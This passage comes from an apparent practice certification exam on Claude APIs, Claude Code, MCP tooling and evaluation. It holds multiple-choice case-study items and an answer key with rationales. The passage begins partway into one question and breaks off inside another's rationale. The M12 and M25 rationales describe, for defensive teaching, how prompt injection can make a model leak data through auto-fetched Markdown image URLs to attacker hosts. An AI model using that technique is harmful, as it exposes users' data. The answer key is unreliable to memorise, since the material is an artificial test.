- B. Automatic compaction (`compact_boundary` at `10:58`) replaced early conversation history with a summary that dropped the first-turn constraint; move persistent rules into the project `CLAUDE.md` (re-injected every turn) **and** add a deterministic `deny` rule / `PreToolUse` hook blocking edits under `/legacy/interlocks`.
- C. Raise the compaction threshold so compaction never runs during a 3-hour refactoring session, guaranteeing the first user message stays verbatim in context without touching `CLAUDE.md`.
- D. Move the directory restriction out of the user prompt and into the `Edit` tool's description string so the model re-reads it every time it selects a file.

---

**M27 (D2).** On CivicBank's nightly `12,000`-item description generator (`6,200`-token shared `style_guide.md`, `01:00` trigger, `07:00` deadline), which design produces the **lowest cost** while meeting the `07:00` deadline?
- A. Submit through the Message Batches API (`50%` discount) and **drop** `cache_control`, because batch discounts and prompt caching cannot be combined on the same request.
- B. Submit through the **Message Batches API** (`50%` discount) with identical `cache_control` on the shared `6,200`-token prefix using the **`1`-hour TTL** (since batch execution is asynchronous and a `5`-minute cache entry may expire before reuse).
- C. Submit through the Message Batches API using the default `5`-minute cache TTL, because all `12,000` batch items are guaranteed to execute sequentially within five minutes.
- D. Keep synchronous realtime calls spread evenly across the six hours from `01:00` to `07:00` with caching disabled so requests never hit workspace rate limits.

---

**M28 (D4).** Looking at CivicBank's `600`-case regression suite above (with storm season starting in January and the old model retiring on `2027-02-28`), which migration plan is most sound?
- A. Switch `100%` of traffic immediately because the overall pass rate rose from `91%` to `93%`, and inspect storm-damage claims during next week's manual review cycle.
- B. Hold the switch specifically for **`storm damage`** claims, adjust and re-evaluate the prompt on that segment until it passes, and roll out the new model **in stages per claim type** ahead of the `2027-02-28` retirement date.
- C. Cancel the migration completely and stay on the retiring model for all four segments until a future release beats the old model on every single category simultaneously.
- D. Re-run the `600`-case suite three more times on the new model and migrate `100%` of traffic if the overall pass rate remains above `91%` in every run.

---

**M29 (D5).** A separate CivicBank intent router handles `2,000,000` requests/day with a `600 ms` `p95` latency budget and a `95.0%` overall golden-set accuracy requirement. Measurements show: `Haiku` (`96.1%` accuracy, `340 ms p95`, `1x` cost), `Sonnet` (`97.0%`, `590 ms p95`, `20x` cost), and `Opus` (`97.2%`, `1,400 ms p95`, `40x` cost). Both `Haiku` (`93.8%`) and `Sonnet` (`94.9%`) dip below `95%` on the single intent `refund_status`. Which tier is justified by the data?
- A. Move the router to **`Haiku`**, because it meets the `95%` overall accuracy bar and stays comfortably inside the `600 ms` `p95` budget at **`1/20th`** the cost of `Sonnet`.
- B. Keep the router on **`Sonnet`**, because its extra `0.9` percentage points of overall accuracy justifies paying `20x` more across `2,000,000` daily requests.
- C. Keep `Sonnet` as the primary tier and configure `Haiku` only as a `429` rate-limit fallback so maximum accuracy is preserved during normal traffic.
- D. Move the router to `Opus` at `effort="low"`, because `Opus` has the highest measured accuracy (`97.2%`) and low effort can be assumed to cut `1,400 ms` below `600 ms`.

---

**M30 (D6).** CivicBank's legacy contract-extraction JSON schema marks `termination_date` (`type: "string"`, `format: "date"`) as `required`, yet `30%` of contracts are evergreen agreements with no termination date—causing the model to fabricate dates like `"2027-06-30"`. Which schema decision fixes the root cause while letting downstream reports distinguish evergreen from fixed-term contracts?
- A. Keep `termination_date` as a required non-null date string and strengthen its description to say `"Copy verbatim; NEVER infer from start_date or notice period."`
- B. Add a required `confidence` float (`0.0` to `1.0`) next to `termination_date` and tell downstream reports to ignore any date whose confidence is below `0.8`.
- C. Remove `termination_date` from the JSON schema entirely and run a second free-text prompt asking whether the contract lists a termination date.
- D. Change `termination_date` to accept either a date string or **`null`** (`["string", "null"]`), keep it in `required` so the key is always present, and instruct the model to return `null` when no date is stated.

---

### Case Study 7: SignalOps Multi-Surface Boundaries, `tool_search` & Observability (`M31`–`M35`)

**Shared Context:** SignalOps operates (1) a serverless PR-review function calling the raw Messages API with **no local repo checkout**; (2) a fare/policy explainer streaming answers through a gateway that saves only the final text string (`other fields stored: none`), with `~1 in 40` answers cutting off mid-sentence; (3) a field-extraction endpoint (`input_tokens=1200`, `output_tokens=2800` comprising `2,300` thinking + `420` prose + `80` JSON fields, output priced `5x` input); and (4) a travel/ops agent connected to `5` MCP servers exposing `140` tools (`~48,000` input tokens per turn, `9%` wrong tool selection between overlapping hotel and activity search tools).

```text
// 1. Serverless PR-review call (no local repo checkout)
resp = client.messages.create(
    model="claude-sonnet-5-5",
    max_tokens=4000,
    messages=[{"role": "user", "content": f"Review this diff:\n{diff}"}],
)

// 2. Explainer gateway records (~1 in 40 cut off mid-sentence)
//   answer_id  stored_text (last 35 chars)             other_fields_stored
//   88201      "...change fee applies before depart"   none
//   88417      "...refundable only where the fare ru"  none

// 3. Field-extraction endpoint (median per request, output costs 5x input)
//   input_tokens: 1,200   output_tokens: 2,800 (2,300 thinking + 420 prose + 80 JSON)

// 4. Travel/ops MCP agent (5 MCP servers)
//   tools_loaded: 140 (~48,000 input tokens)   tools_used_per_task: 3-5
//   wrong_tool_selections: 9% (overlapping hotel vs. activity search tools)
```

**M31 (D2).** SignalOps's serverless PR-review function calls `client.messages.create(...)` directly and ignores the naming conventions stored in the repository's `CLAUDE.md` (which Claude Code honors on developer laptops). The function has no checkout of the repo and cannot install CLI tools. What fixes this?
- A. Issue the serverless function an API key from the same Anthropic workspace as the developers' Claude Code sessions, because workspace scope automatically injects repository `CLAUDE.md` instructions.
- B. Fetch `CLAUDE.md` contents from the Git host API and pass them explicitly in the **`system`** parameter of each Messages API call, because the raw API receives only what your code sends.
- C. Rebuild the function using `claude-agent-sdk` with `setting_sources=["project"]` so it reads `CLAUDE.md` automatically even without a repository checkout on disk.
- D. Split the incoming PR diff into one Messages API call per changed file so shorter diffs stop crowding out the repository's conventions from the model's attention.

---

**M32 (D4).** On SignalOps's explainer gateway (`~1 in 40` answers cut off mid-sentence, gateway logs only final text), three engineers suggest immediate fixes: raise `max_tokens`, retry answers under `200` words, or add `"Always finish your answer"` to the system prompt. Which step must happen **first**?
- A. Raise `max_tokens` globally, because any answer ending mid-sentence is guaranteed to have hit the output token ceiling.
- B. Retry every response shorter than `200` words that does not end with a period, treating truncated output as a transient network glitch.
- C. Instrument the gateway to record **`stop_reason`, `usage`, `request_id`, and any SSE `error` event** for every response, then classify a week of cut-off cases by root cause before changing limits, prompts, or retries.
- D. Repeat `"Always finish your answer"` at the end of both the system prompt and each user message to discourage early `end_turn` stops.

---

**M33 (D5).** *(Select TWO)* On SignalOps's field-extraction endpoint (`input_tokens=1,200`, `output_tokens=2,800`: `2,300` thinking + `420` unused prose + `80` JSON fields; output costs `5x` input; technician waits synchronously for each result), **which TWO changes address the dominant cost driver?**
- A. Add a `cache_control` breakpoint at the end of the `1,200`-token input prompt so repeat calls read input tokens at `0.1x` base price.
- B. Lower **`output_config.effort`** (for example, to `"low"`), because the extraction is simple and well-specified and `2,300` of the `2,800` output tokens are unnecessary thinking.
- C. Submit the live technician requests through the Message Batches API to cut both input and output token prices by `50%`.
- D. Request **only the 6 structured JSON fields** via `output_config.format` and eliminate the `420`-token unused prose explanation.
- E. Set `max_tokens=500` on every request without changing `effort` or the prompt so no call can exceed `500` generated tokens.

---

**M34 (D6).** SignalOps's `900`-review sentiment classifier fails `162` times (`149` sarcastic reviews labeled `"positive"`, e.g. `"Great, another cold breakfast."`, `13` other). Appending `"IMPORTANT: be extremely accurate!!!"` only dropped failures to `161`. Which revision fixes the failure and keeps it verifiable?
- A. Add `50` ordinary positive and negative production reviews as few-shot examples so the model sees more examples of each label overall.
- B. Add a clear sarcasm rule to the prompt, paste all `149` failing reviews into the prompt as examples, and remove those `149` reviews from the regression set so the set no longer duplicates the prompt.
- C. State explicitly how sarcastic reviews must be labeled, add a few **diverse newly written sarcasm examples** (not copied from the regression set), and **keep** the `149` failing reviews in the held-out regression set.
- D. Copy one sarcastic review from the regression set into the prompt and move `"IMPORTANT: be extremely accurate!!!"` to the very top line of the system prompt.

---

**M35 (D8).** *(Select TWO)* SignalOps's travel/ops agent loads `140` tools from `5` MCP servers (`~48,000` input tokens per request, `9%` wrong tool selection mostly between overlapping hotel and activity search tools), even though typical tasks use only `3`–`5` tools. **Which TWO changes fix both token cost and tool-selection accuracy?**
- A. Enable **`tool_search` with `defer_loading`** on rarely used specialist tools, keeping only the `3`–`5` core tools loaded eagerly on every request.
- B. **Consolidate/merge overlapping tools** and **namespace** remaining tool names by service prefix (for example, `hotels__search` vs. `activities__search`).
- C. Force `tool_choice={"type": "tool", "name": ...}` on every turn from an application-side keyword routing table so Claude never picks the wrong tool.
- D. Copy the full schemas of all `140` tools a second time into the system prompt grouped by service, with prose advice on which tool to prefer.
- E. Keep all `140` tools eagerly loaded and raise `output_config.effort` to `"high"` so Claude spends more thinking tokens choosing among ambiguous definitions.

---

## Answer Key & Detailed Rationales

### Case Study 1 (`M1`–`M5`)

- **M1: B** — **Domain 1 · Agents and Workflows (`D1.2`: Session Continuation on Shared CI Runners)**
  - ✅ **Why Correct:** `--output-format json` emits a unique `session_id` for the `analyse` run, and passing `--resume <session_id>` resumes **that exact conversation** regardless of any lint/docs jobs that ran in `/srv/ci/harborgrid` during the 15-minute test gate.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** A host-level mutex stalls every other CI job for 15+ minutes and deadlocks if a job crashes before releasing the lock.
    - **C:** Merging `analyse` and `fix` violates the hard constraint requiring `test_gate` to run between them.
    - **D:** Passing only the summary text `result` loses the original conversation's intermediate file reads and reasoning history.
  - 💡 **When to Pick Which (Exam Hint):** On shared CI directories or multi-job workflows, never rely on `--continue` (most recent session wins); always capture **`session_id`** and pass **`--resume <session_id>`**.

- **M2: B** — **Domain 2 · Applications and Integration (`D2.3`: Plugin Dependency Semver Tag Format)**
  - ✅ **Why Correct:** Claude Code resolves plugin dependency ranges against Git tags named **`<plugin-name>--v<version>`**. Plain `v2.1.6` lacks the required prefix, so `policy-guard--v2.1.4` wins for `"~2.1.0"`. Run `claude plugin tag` to produce the properly prefixed tag.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** `"~2.1.0"` already allows `2.1.x` patch releases; `"^2.1.0"` would also pull `2.2.0` minor bumps unexpectedly.
    - **C:** Marketplace installs do resolve semver ranges; `--plugin-dir` is for local development, not fixing a tag naming defect.
    - **D:** Dependency resolution inspects Git tag names, not Markdown tables in `README.md`.
  - 💡 **When to Pick Which (Exam Hint):** Missing plugin patch updates usually trace to tag naming: Claude Code expects **`<plugin-name>--v<version>`**, not bare `v<version>`.

- **M3: B** — **Domain 3 · Claude Code (`D3.1`: Local vs. Cloud Session Configuration Boundaries)**
  - ✅ **Why Correct:** Cloud sessions launched from `claude.ai/code` execute inside a fresh clone of the repository and **cannot read `~/.claude/` on the engineer's laptop**. Shared team conventions belong in the repo; personal preferences belong in the cloud environment's setup script.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** All Claude Code surfaces share the same engine; the issue is filesystem isolation, not missing feature support.
    - **C:** Local `~/.claude` settings are never cloud-synced automatically by logging in and out.
    - **D:** User-level files were never loaded into the cloud clone, so nothing was overridden by project `CLAUDE.md`.
  - 💡 **When to Pick Which (Exam Hint):** When `claude.ai/code` ignores `~/.claude/`, remember cloud sessions start from a **fresh repo clone**—use an environment **setup script** for personal prefs.

- **M4: C** — **Domain 6 · Prompt and Context Engineering (`D6.2` / `D3.2`: Preventing Autonomous Skill Invocation)**
  - ✅ **Why Correct:** Adding **`disable-model-invocation: true`** in `SKILL.md` frontmatter deterministically prevents Claude from invoking `/release` on its own while keeping the body out of context until an engineer explicitly runs `/release`.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Stronger description wording remains probabilistic and can still mis-trigger on phrases like `"ready to ship"`.
    - **B:** Moving 140 lines into `CLAUDE.md` bloats every session's context and still leaves invocation at the model's discretion.
    - **D:** Subagents can still be delegated autonomously if their description matches casual remarks.
  - 💡 **When to Pick Which (Exam Hint):** For dangerous or side-effecting skills that must run **only when a human types `/command`**, set **`disable-model-invocation: true`**.

- **M5: B** — **Domain 7 · Security and Safety (`D7.2`: Hook Exit Code Semantics)**
  - ✅ **Why Correct:** In Claude Code shell hooks, **exit code `1`** is a non-blocking error that allows the tool call to proceed. **Exit code `2`** deterministically blocks tool execution and returns `stderr` as feedback to Claude.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Writing to `stdout` does not turn exit code `1` into a blocking decision.
    - **C:** Shared project `.claude/settings.json` supports blocking `PreToolUse` hooks; the defect is the exit code, not the file location.
    - **D:** System-prompt warnings are advisory and cannot deterministically prevent destructive commands.
  - 💡 **When to Pick Which (Exam Hint):** Remember hook exit codes: **`0` = allow**, **`1` = non-blocking error (still runs!)**, **`2` = deterministic block**.

---

### Case Study 2 (`M6`–`M10`)

- **M6: B** — **Domain 1 · Agents and Workflows (`D1.3`: Agent Loop Termination on `stop_reason`)**
  - ✅ **Why Correct:** An agent loop terminates when the model stops emitting `tool_use` (for example, `stop_reason == "end_turn"`). Matching a magic phrase like `"TASK COMPLETE"` ignores the API's own signal, and a hard `MAX_TURNS` ceiling protects against runaway loops.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Moving the same magic-phrase check into a subagent repeats the exact same termination bug.
    - **C:** The failure began at turn `7` with a short context—not from context overflow or forgotten instructions.
    - **D:** Sending `"Please continue"` on `end_turn` still ignores completion and burns up to `43` extra turns.
  - 💡 **When to Pick Which (Exam Hint):** Always drive custom loops with **`stop_reason == "tool_use"`** plus a hard **`MAX_TURNS`** cap—never magic completion phrases.

- **M7: B** — **Domain 2 · Applications and Integration (`D2.1`: Turn-Boundary History Trimming)**
  - ✅ **Why Correct:** Every `tool_result` block in a `user` message must immediately follow an `assistant` message containing its matching `tool_use_id`. Slicing `history[-12:]` can cut between a `tool_use` and its `tool_result`, triggering `HTTP 400`. Trim strictly on a **turn boundary**.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** System prompts live in the top-level `system` parameter, not `history[0]`, and `history[-11:]` can still split a tool exchange.
    - **C:** `tool_choice={"type": "none"}` governs new calls, not historical message validation.
    - **D:** `HTTP 400` is a deterministic structural error; retrying or raising `MAX_MSGS` does not fix splitting a tool pair.
  - 💡 **When to Pick Which (Exam Hint):** Never slice message histories by raw index count (`history[-N:]`); always trim on a **complete turn boundary**.

- **M8: A, D** — **Domain 4 · Eval, Testing, and Debugging (`D4.1`: Regression Gating with Repeated Trials & Incident Cases)**
  - ✅ **Why Correct:** Because model output varies from run to run, comparing **both** old and new prompts on the **same golden set** across repeated trials (for example, `5` trials each) yields a statistically valid regression check (**A**). Adding the **two historical timezone incidents** turns real past failures into permanent regression guards (**D**).
  - ❌ **Why Other Options Are Incorrect:**
    - **B:** A single run against last quarter's static number ignores variance and potential environmental drift.
    - **C:** Asking a model to opine on prompt text measures text similarity, not actual task behavior on the dataset.
    - **E:** Shipping unverified to live dispatchers tests on real customers with slow, noisy feedback.
  - 💡 **When to Pick Which (Exam Hint):** Good regression gates compare **old vs. new on the same golden set across repeated trials** and **permanently add past incidents**.

- **M9: B** — **Domain 5 · Model Selection and Optimization (`D5.3`: Dominant Cost Driver in Growing Tool Loops)**
  - ✅ **Why Correct:** The `4,000`-token static prefix is already cached; the `8x` bill explosion comes from **`171,600` uncached history tokens** bloated by raw `2,038`-token supplier JSON records. Shape the tool response to return only the 3 fields needed, prune stale tool results (`clear_tool_uses_20250919`), and use a rolling/automatic cache breakpoint on the conversation tail.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Extending TTL on an already-hit `4,000`-token prefix does nothing for the `167,600` growing uncached tokens.
    - **C:** Caching the first user message only adds a few hundred tokens to the cached prefix.
    - **D:** Raising `max_tokens` increases output cost without removing bloated input payloads.
  - 💡 **When to Pick Which (Exam Hint):** Always inspect `usage` to find the **dominant cost driver**: bloated tool history needs **response shaping + pruning + rolling tail cache**, not a longer static TTL.

- **M10: B** — **Domain 8 · Tools and MCP (`D8.1`: Tool Response Shaping & Pagination)**
  - ✅ **Why Correct:** Returning `1,850` raw rows (`~212,000` tokens) when the caller only needs monthly aggregates and the top `5` orders violates response-shaping best practices. Aggregate and sort server-side and return only minimal fields plus pagination controls.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** The Batch API reduces cost by `50%` asynchronously; it does not increase the context window or replace response shaping.
    - **C:** A prose warning in `description` cannot fix a tool that dumps `212K` tokens whenever called for a quarter.
    - **D:** Wrapping all `1,850` rows in CSV/XML still consumes massive context tokens.
  - 💡 **When to Pick Which (Exam Hint):** When a tool returns `100K+` tokens of raw rows, **aggregate and paginate server-side** rather than dumping raw records into context.

---

### Case Study 3 (`M11`–`M15`)

- **M11: C** — **Domain 1 · Agents and Workflows (`D1.3`: Subagent Resumption by Agent ID)**
  - ✅ **Why Correct:** Every fresh subagent invocation starts with an **empty context**. Resuming the first subagent **by its agent ID** preserves the pages it already read in that session, avoiding a redundant 300-page re-read.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Clause 14 was *not* in the 12 findings, so passing only those 12 findings still forces a full re-read.
    - **B:** Returning all 300 pages into the parent agent defeats subagent context isolation.
    - **D:** Prompting a subagent to "remember" cannot persist memory across fresh, stateless subagent spawns.
  - 💡 **When to Pick Which (Exam Hint):** To ask follow-ups about data an isolated subagent already read, **resume that subagent by its ID** rather than spawning a new one or flooding the parent.

- **M12: C** — **Domain 7 · Security and Safety (`D7.1` / `D7.2`: Blocking Markdown Image Exfiltration)**
  - ✅ **Why Correct:** Browsers automatically fetch Markdown image URLs (`![](https://...)`) with zero user clicks, leaking query-string data even when `sanitizeHtml` is on. Restricting **`imageSources`** to NorthStar's own trusted CDN host allowlist blocks exfiltration deterministically regardless of model output.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** System-prompt rules are probabilistic and vulnerable to indirect prompt injection.
    - **B:** `allowLinks: false` blocks clickable `<a>` links, not auto-fetched `<img>` tags rendered from Markdown.
    - **D:** The payload is Markdown image syntax, not raw HTML `<script>` markup, and `sanitizeHtml` was already enabled.
  - 💡 **When to Pick Which (Exam Hint):** Stop Markdown image data exfiltration with a **host allowlist (`imageSources` / CSP `img-src`)**, not `sanitizeHtml` or prompt rules.

- **M13: B** — **Domain 3 · Claude Code (`D3.1` / `D8.2`: `.mcp.json` `url_missing_type` & Silent CI Exit `0`)**
  - ✅ **Why Correct:** Remote HTTP entries in `.mcp.json` require **`"type": "http"`**. Missing it causes `url_missing_type` inside `system/init`'s `mcp_server_errors` while `claude -p` still exits `0`. Add `"type": "http"` and fail CI when `mcp_server_errors` is non-empty or the expected server is absent from `mcp_servers`.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Validation fails before connecting, so timeouts do not help, and putting secrets in URL query parameters leaks credentials in logs.
    - **C:** `--bare` skips `.mcp.json` auto-discovery altogether.
    - **D:** `settings.local.json` is personal/gitignored and not the right place for shared `.mcp.json` servers.
  - 💡 **When to Pick Which (Exam Hint):** Always include **`"type": "http"`** on remote `.mcp.json` servers, and assert **`mcp_server_errors` is empty** in CI because `claude -p` can exit `0` otherwise.

- **M14: A** — **Domain 6 · Prompt and Context Engineering (`D6.2`: Modern Model Prompt Over-Triggering)**
  - ✅ **Why Correct:** Newer Claude models follow emphatic system-prompt wording much more strictly than older 2024 models, turning `"CRITICAL: You MUST ALWAYS search"` into `96%` search calls on greetings. Replace absolute wording with calm, conditional guidance and rerun the regression set.
  - ❌ **Why Other Options Are Incorrect:**
    - **B:** Patching individual uppercase exceptions creates brittle whack-a-mole prompts while leaving the absolute rule active.
    - **C:** Lowering `effort` globally degrades reasoning on hard substantive policy questions while still commanding a search every turn.
    - **D:** A `<5`-word heuristic misfires on short genuine questions like `"Refund window?"` or `"Cancel fee?"`.
  - 💡 **When to Pick Which (Exam Hint):** When migrating legacy prompts to `4.6+`/`5.x`, dial back old `"CRITICAL: MUST ALWAYS"` wording into **calm conditional criteria** to stop over-triggering.

- **M15: A** — **Domain 8 · Tools and MCP (`D8.1` / `D7.2`: Session-Scoped Narrow Tools Over Raw SQL)**
  - ✅ **Why Correct:** Exposing raw `query_hr(sql)` lets the model choose both *what* to read and *whose* data to query. Replacing it with **narrow, purpose-built tools** (e.g., `get_my_leave_balance()`) that take **no `employee_id` parameter** and derive identity strictly from the authenticated server session prevents cross-employee access deterministically.
  - ❌ **Why Other Options Are Incorrect:**
    - **B:** Prompt instructions are probabilistic and can be bypassed via prompt injection.
    - **C:** Keyword blocklists on SQL strings are trivial to bypass (aliases, views, comments, `SELECT *`).
    - **D:** An LLM reviewing SQL written by another LLM is still probabilistic and vulnerable to the same framing.
  - 💡 **When to Pick Which (Exam Hint):** Prefer **narrow session-scoped tools** (server derives user/tenant ID from auth context) over generic SQL tools, keyword filters, or prompt warnings.

---

### Case Study 4 (`M16`–`M20`)

- **M16: B** — **Domain 6 · Prompt and Context Engineering (`D6.1`: Compaction vs. Tool-Output Pruning)**
  - ✅ **Why Correct:** Match the context technique to what fills the window. Plain-dialogue tutoring chats contain almost zero tool outputs, so **server-side compaction (`compact_20260904`)** with explicit summary instructions preserving the syllabus, essay prompt, and standing corrections is the right fit.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** `clear_tool_uses_20250919` removes almost nothing when there are few tool calls.
    - **C:** Dropping the oldest `100` messages deletes the exact early syllabus rules and corrections that must survive.
    - **D:** Delegating every turn to an isolated subagent breaks conversational continuity needed for tutoring.
  - 💡 **When to Pick Which (Exam Hint):** Tool-heavy bloat → **`clear_tool_uses`**. Dialogue-heavy long thread needing early decisions kept → **Compaction (`compact_20260904`)** with preservation instructions.

- **M17: B** — **Domain 5 · Model Selection and Optimization (`D5.1`: `max_tokens` Caps Thinking + Visible Text)**
  - ✅ **Why Correct:** **`max_tokens` caps both adaptive thinking tokens and visible output tokens combined.** At `effort="high"` on a `4,200`-word essay, thinking consumed almost all `2,000` tokens, cutting off the visible feedback early. Raise `max_tokens` well above `2,000` (or tune `effort`).
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** `effort` is a behavioral signal, not a token budget; raising `effort` to `"max"` increases thinking inside the *same* `2,000` cap and makes truncation worse.
    - **C:** Input tokens were only `~6,480`; the ceiling hit was `output_tokens=2000` (`stop_reason="max_tokens"`).
    - **D:** Safety refusals report `stop_reason="refusal"`, not `stop_reason="max_tokens"`.
  - 💡 **When to Pick Which (Exam Hint):** With adaptive thinking enabled, **`output_tokens` includes thinking**—always size `max_tokens` for thinking **plus** final answer.

- **M18: A** — **Domain 4 · Eval, Testing, and Debugging (`D4.1`: Judge Rubric Overfitting)**
  - ✅ **Why Correct:** Repeatedly tuning a rubric on the same `60` essays and measuring `95%` on those same `60` essays is **overfitting** (confirmed by the `71%` unseen spot check). Revoke gating authority, refine the rubric, and validate on a **fresh held-out** human-labeled set (`Cohen's kappa >= 0.70`).
  - ❌ **Why Other Options Are Incorrect:**
    - **B:** `200` production items are already strong evidence; leaving an uncalibrated judge gating lets weak feedback ship.
    - **C:** Majority voting cuts random variance, not systematic rubric bias/leniency.
    - **D:** Merging disagreements into the tuning set and re-scoring on the same set repeats the exact overfitting mistake.
  - 💡 **When to Pick Which (Exam Hint):** Never measure judge agreement on the examples used to tune its rubric; always validate on a **fresh held-out** human-labeled set.

- **M19: B** — **Domain 5 · Model Selection and Optimization (`D5.3`: Batch API for Unique Non-Urgent Workloads)**
  - ✅ **Why Correct:** Every student letter has a unique input (`no` shared cacheable prefix) and a `63`-hour turnaround deadline (Friday `18:00` → Monday `09:00`). The **Message Batches API** cuts both input and output token prices by **`50%`** within `24` hours with minimal risk.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Unique per-student inputs produce `0%` cache hits, adding `1.25x` write overhead for nothing.
    - **C:** Parallelizing realtime calls shortens wall time but leaves total token cost completely unchanged.
    - **D:** Letters average `650` output tokens, so `max_tokens=300` truncates every letter mid-sentence.
  - 💡 **When to Pick Which (Exam Hint):** Unique inputs + asynchronous deadline (`<= 24h`) + no `ZDR` blocker = **Message Batches API (`50%` off)**.

- **M20: B** — **Domain 8 · Tools and MCP (`D8.2`: `stdio` Transport Reserves `stdout` for JSON-RPC)**
  - ✅ **Why Correct:** On `stdio` MCP transport, **`stdout` carries the JSON-RPC protocol stream**. Any `print()` call writes plain text into `stdout` and corrupts message parsing. Route diagnostics to `stderr` or a `logging` handler configured for `stderr`.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Returning plain strings from `@mcp.tool()` is valid in MCP.
    - **C:** `stdio` handles string arguments natively; switching transport only hides the `print()` bug.
    - **D:** The failure is JSON parse corruption, not a timeout.
  - 💡 **When to Pick Which (Exam Hint):** In local `stdio` MCP servers, **never `print()` to `stdout`**—always log to **`stderr`**.

---

### Case Study 5 (`M21`–`M25`)

- **M21: B** — **Domain 1 · Agents and Workflows / Domain 2 (`D1.3` / `D2.1`: Resuming `pause_turn`)**
  - ✅ **Why Correct:** When a server-side tool loop (like `web_search`) hits its iteration limit, it returns `stop_reason="pause_turn"`. Resume it by appending the assistant message content **unchanged** with **no trailing `user` message** and resending with the same `tools`.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Inserting a synthetic `user` `"Please continue"` turn breaks the documented `pause_turn` continuation format.
    - **C:** Only `1,912` of `8,000` output tokens were used—the loop paused on server-tool iterations, not `max_tokens`.
    - **D:** `web_search` is a **server tool** executed by Anthropic, not a client tool.
  - 💡 **When to Pick Which (Exam Hint):** On **`stop_reason="pause_turn"`**, replay the assistant content **verbatim with no user message** to resume the server loop.

- **M22: D** — **Domain 2 · Applications and Integration (`D2.4`: Mid-Stream `overloaded_error` Handling)**
  - ✅ **Why Correct:** Once an SSE stream starts with `HTTP 200 OK`, transient overload arrives as an **`event: error` (`overloaded_error`)** rather than `HTTP 529`, and the SDK does **not** automatically retry mid-stream. Branch on `overloaded_error`, discard partial text, and retry the request with backoff and jitter.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Raising `max_retries` does not make the SDK retry errors inside an already-open stream.
    - **B:** Mid-stream overload surfaces as an `error` event / `APIStatusError (status_code=200)`, not `APIConnectionError`.
    - **C:** The overload occurred *after* `HTTP 200` headers were already sent.
  - 💡 **When to Pick Which (Exam Hint):** Always handle mid-stream **`event: error` (`overloaded_error`)** explicitly after `HTTP 200`: discard partial output and retry with backoff.

- **M23: B** — **Domain 3 · Claude Code (`D3.1` / `D3.2`: Project-Scoped `.mcp.json` With Env-Var Interpolation)**
  - ✅ **Why Correct:** `--scope project` writes a committable `.mcp.json` at the repo root so every teammate gets the server automatically, while **`${APEX_MCP_TOKEN}`** keeps the secret out of Git.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Never commit `~/.claude.json`; it is private user-local state.
    - **C:** Never commit secrets or `.claude/settings.local.json`.
    - **D:** Default local scope lives in `~/.claude.json` and never syncs across Git clones.
  - 💡 **When to Pick Which (Exam Hint):** Share team MCP servers with **`--scope project` (`.mcp.json`) + `${ENV_VAR}`** secret interpolation.

- **M24: A** — **Domain 6 · Prompt and Context Engineering (`D6.3` / `D6.4`: Citations vs. Structured Outputs)**
  - ✅ **Why Correct:** **`citations={"enabled": True}` cannot be combined with `output_config.format`** (`HTTP 400`). To get platform-verified verbatim passages (not model-typed quotes) plus `"not found"` abstention, keep `citations` enabled on both documents, remove `output_config.format`, and state the `"not found"` exit explicitly.
  - ❌ **Why Other Options Are Incorrect:**
    - **B:** Model-typed quotes inside JSON are unverified free text and can be fabricated.
    - **C:** Mixing documents with and without `citations` in one request is invalid, and `output_config.format` still clashes.
    - **D:** `search_result` citations also conflict with `output_config.format`.
  - 💡 **When to Pick Which (Exam Hint):** **`citations` + `output_config.format` = `HTTP 400`**. If verbatim platform-verified citations are mandatory, drop `output_config.format`.

- **M25: A, E** — **Domain 7 · Security and Safety (`D7.1` / `D7.2`: Layered Prompt Injection Defense)**
  - ✅ **Why Correct:** A deterministic **hostname allowlist** inside `fetch_url` blocks outbound exfiltration to attacker domains regardless of model compliance (**A**). Isolating untrusted supplier text and fetched pages inside **delimited, data-labeled context** (or a tool-less quarantine subagent) with least privilege limits prompt-injection authority (**E**).
  - ❌ **Why Other Options Are Incorrect:**
    - **B:** System-prompt warnings and few-shot examples are probabilistic and cannot replace deterministic egress controls.
    - **C:** Removing `order_history` breaks the legitimate support workflow.
    - **D:** Weekly audit logging detects the leak *after* data has already been exfiltrated.
  - 💡 **When to Pick Which (Exam Hint):** Defense-in-depth for external fetch agents = **deterministic domain allowlist + untrusted data isolation/quarantine**.

---

### Case Study 6 (`M26`–`M30`)

- **M26: B** — **Domain 1 · Agents and Workflows (`D1.2` / `D6.1`: Compaction Drops Early Rules)**
  - ✅ **Why Correct:** The `compact_boundary` event at `10:58` summarized away the first-turn user rule. Put persistent rules in **`CLAUDE.md`** (re-injected every turn) **and** enforce non-negotiable protections with a deterministic **`deny` rule or `PreToolUse` hook**.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Repeating the prompt every 50 turns is fragile and can still be summarized away by a later compaction.
    - **C:** Raising the compaction threshold only delays the next summary during multi-hour sessions.
    - **D:** Tool descriptions are still advisory guidance, not deterministic enforcement.
  - 💡 **When to Pick Which (Exam Hint):** Rules given only in turn 1 vanish after `compact_boundary`. Persist guidance in **`CLAUDE.md`** and enforce invariants in **`deny` rules / `PreToolUse` hooks**.

- **M27: B** — **Domain 5 · Model Selection and Optimization (`D5.3`: Stacking Batch API + `1h` Prompt Caching)**
  - ✅ **Why Correct:** Batch API (`50%` discount) **stacks** with prompt caching. Because batch processing runs asynchronously (up to `24` hours), use identical `cache_control` on the shared `6,200`-token `style_guide.md` with **`ttl="1h"`** so cache entries survive longer scheduling gaps.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Batch discounts and prompt caching *can* stack—dropping caching wastes significant savings on the shared `6,200`-token prefix.
    - **C:** Batches make no 5-minute sequential completion guarantee, so `5m` entries risk expiring.
